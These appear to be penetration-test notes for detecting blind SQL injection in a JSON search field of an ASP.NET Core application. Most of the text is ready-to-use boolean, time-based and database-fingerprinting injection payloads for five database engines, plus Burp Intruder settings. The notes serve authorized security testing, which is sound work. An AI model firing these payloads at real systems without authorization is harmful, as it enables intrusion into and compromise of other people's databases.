# Blind SQL Injection Detection — Pentest Notes

> **Scope:** Authorized UAT web application pentest
> **Target stack:** VueJS frontend, Kestrel / ASP.NET Core backend
> **Request type:** JSON body — `{"searchvalue":"PAYLOAD"}`
> **Goal:** Detect SQL injection vulnerability and fingerprint the database — no data extraction

---

## Context & Constraints

- UAT environment — slow and unstable connection
- No error messages returned from server
- SQLmap not usable (connection refused, proxy issues)
- Manual testing via **Burp Suite Repeater / Intruder** only

---

## Testing Strategy

```
1. Boolean TRUE  →  note response
2. Boolean FALSE →  note response
3. If different  →  CONFIRMED (stop, no need for time-based)
4. If identical  →  move to time-based
5. Baseline time →  send normal payload, note response millis
6. Time payload  →  send with 10-15s delay, note response millis
7. If delayed    →  CONFIRMED
```

---

## Burp Repeater Setup

Intercept the search request, send to **Repeater**, modify the JSON value each time:

```json
{"searchvalue":"YOUR_PAYLOAD_HERE"}
```

Keep separate tabs for **TRUE baseline** and **FALSE baseline** for easy comparison.

---

## Step 1 — Confirm Boolean TRUE/FALSE Difference

### Basic Quote Probing (detect unsanitized input)

```json
{"searchvalue":"'"}
{"searchvalue":"''"}
{"searchvalue":"\""}
{"searchvalue":"\\"}
```

Watch for any response change — different length, empty result, different JSON structure.

---

### Boolean TRUE Payloads (expect NORMAL results)

```json
{"searchvalue":"test' AND '1'='1'--"}
{"searchvalue":"test' AND '1'='1'-- -"}
{"searchvalue":"test' AND '1'='1'/*"}
{"searchvalue":"test' AND 1=1--"}
{"searchvalue":"test' AND 1=1-- -"}
{"searchvalue":"test') AND ('1'='1"}
{"searchvalue":"test') AND (1=1)--"}
{"searchvalue":"test\" AND \"1\"=\"1\"--"}
{"searchvalue":"test\" AND 1=1--"}
```

---

### Boolean FALSE Payloads (expect EMPTY/DIFFERENT results)

```json
{"searchvalue":"test' AND '1'='2'--"}
{"searchvalue":"test' AND '1'='2'-- -"}
{"searchvalue":"test' AND '1'='2'/*"}
{"searchvalue":"test' AND 1=2--"}
{"searchvalue":"test' AND 1=2-- -"}
{"searchvalue":"test') AND ('1'='2"}
{"searchvalue":"test') AND (1=2)--"}
{"searchvalue":"test\" AND \"1\"=\"2\"--"}
{"searchvalue":"test\" AND 1=2--"}
```

> ✅ **Confirmed vulnerable** if TRUE payloads return normal results AND FALSE payloads return empty/different results consistently.

---

### OR-Based TRUE (use carefully — may return ALL rows)

```json
{"searchvalue":"' OR '1'='1'--"}
{"searchvalue":"' OR 1=1--"}
{"searchvalue":"' OR 'x'='x'--"}
{"searchvalue":"\" OR \"1\"=\"1\"--"}
```

---

### Comment Style Variations

```json
{"searchvalue":"test'--"}
{"searchvalue":"test'-- -"}
{"searchvalue":"test'/*"}
{"searchvalue":"test'#"}
{"searchvalue":"test';--"}
```

> `#` is **MySQL only** — if `#` works but `--` doesn't, strong MySQL hint.

---

## Step 2A — DB Fingerprint via Boolean (No Timing)

Once vulnerability is confirmed, send these and compare against your TRUE baseline.

### SQL Server

```json
{"searchvalue":"test' AND DB_NAME() IS NOT NULL--"}
{"searchvalue":"test' AND SUBSTRING(@@version,1,1)='M'--"}
{"searchvalue":"test' AND @@SERVERNAME IS NOT NULL--"}
{"searchvalue":"test' AND CONVERT(int,@@version) IS NOT NULL--"}
```

### MySQL

```json
{"searchvalue":"test' AND DATABASE() IS NOT NULL--"}
{"searchvalue":"test' AND SUBSTRING(VERSION(),1,1)='8'--"}
{"searchvalue":"test' AND SUBSTRING(VERSION(),1,1)='5'--"}
{"searchvalue":"test' AND USER() IS NOT NULL--"}
{"searchvalue":"test' AND 1=1#"}
```

### PostgreSQL

```json
{"searchvalue":"test' AND CURRENT_DATABASE() IS NOT NULL--"}
{"searchvalue":"test' AND SUBSTRING(VERSION(),1,10)='PostgreSQL'--"}
{"searchvalue":"test' AND CURRENT_USER IS NOT NULL--"}
{"searchvalue":"test' AND pg_sleep(0) IS NOT NULL--"}
```

### Oracle

```json
{"searchvalue":"test' AND (SELECT 'x' FROM dual) IS NOT NULL--"}
{"searchvalue":"test' AND ROWNUM=1--"}
{"searchvalue":"test' AND (SELECT COUNT(*) FROM v$version)>0--"}
```

> `dual` and `ROWNUM` are **Oracle exclusive** — instant confirmation.

### SQLite

```json
{"searchvalue":"test' AND SQLITE_VERSION() IS NOT NULL--"}
{"searchvalue":"test' AND typeof(1)='integer'--"}
```

---

## Step 2B — DB Fingerprint via Time-Based

Use when boolean responses look identical and you cannot tell TRUE from FALSE.

**First measure your baseline response time** in Burp Repeater with a normal request (e.g. `~3-4 seconds`). Then use a delay significantly larger (10-15s) so it's unambiguous from normal latency.

Check response time in Burp Repeater — bottom right corner:
```
200 OK   4,231 bytes   12,847 millis
```

### SQL Server

```json
{"searchvalue":"test'; WAITFOR DELAY '0:0:10'--"}
{"searchvalue":"test' WAITFOR DELAY '0:0:10'--"}
{"searchvalue":"test'; WAITFOR DELAY '0:0:10'-- -"}
{"searchvalue":"test' AND 1=1; WAITFOR DELAY '0:0:10'--"}
{"searchvalue":"test'); WAITFOR DELAY '0:0:10'--"}
```

### MySQL

```json
{"searchvalue":"test' AND SLEEP(10)--"}
{"searchvalue":"test' AND SLEEP(10)-- -"}
{"searchvalue":"test' AND SLEEP(10)#"}
{"searchvalue":"test') AND SLEEP(10)--"}
{"searchvalue":"test' OR SLEEP(10)--"}
{"searchvalue":"test' AND 1=1 AND SLEEP(10)--"}
```

### PostgreSQL

```json
{"searchvalue":"test'; SELECT pg_sleep(10)--"}
{"searchvalue":"test' AND 1=1; SELECT pg_sleep(10)--"}
{"searchvalue":"test'); SELECT pg_sleep(10)--"}
{"searchvalue":"test' AND (SELECT pg_sleep(10)) IS NOT NULL--"}
```

### Oracle

```json
{"searchvalue":"test' AND 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('x',10)=1--"}
{"searchvalue":"test' OR 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('x',10)=1--"}
{"searchvalue":"test' AND DBMS_LOCK.SLEEP(10)--"}
```

### SQLite

```json
{"searchvalue":"test' AND 1=1 AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000))))--"}
{"searchvalue":"test' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000))))--"}
```

> SQLite has no sleep function — `RANDOMBLOB` with a large number forces CPU work to simulate delay. Tune the number up/down based on server speed.

---

## Quick Reference — What Confirms Which DB

| Payload that returns TRUE / delays | DB Confirmed |
|---|---|
| `DB_NAME() IS NOT NULL` | SQL Server |
| `SUBSTRING(@@version,1,1)='M'` | SQL Server |
| `WAITFOR DELAY` causes delay | SQL Server |
| `DATABASE() IS NOT NULL` | MySQL |
| `#` works as comment | MySQL |
| `SLEEP(10)` causes delay | MySQL |
| `CURRENT_DATABASE() IS NOT NULL` | PostgreSQL |
| `pg_sleep(10)` causes delay | PostgreSQL |
| `SELECT 'x' FROM dual` works | Oracle |
| `ROWNUM=1` works | Oracle |
| `DBMS_PIPE.RECEIVE_MESSAGE` causes delay | Oracle |
| `SQLITE_VERSION() IS NOT NULL` | SQLite |
| `RANDOMBLOB` causes CPU delay | SQLite |

---

## Burp Intruder Setup (for Boolean Brute-force)

1. Send injectable request to **Intruder**
2. Mark payload position around the search value
3. Payload type: **Simple list** — paste TRUE/FALSE payloads
4. **Options → Grep Match** — add your TRUE response string (e.g. `"data":[{`)
5. **Resource Pool** settings for slow UAT:
   - Maximum concurrent requests: `1`
   - Delay between requests: `2000ms`

---

## Notes

- Stack (.NET / Kestrel) commonly uses SQL Server but **never assume** — always fingerprint
- .NET with Entity Framework or Dapper can connect to any DB
- JSON body injection targets the value field — also try nested fields if present
- Always confirm both TRUE and FALSE consistently before concluding vulnerability
- Document every payload sent and response received for your report

---

*Generated during authorized penetration test — for reporting and reference purposes only.*
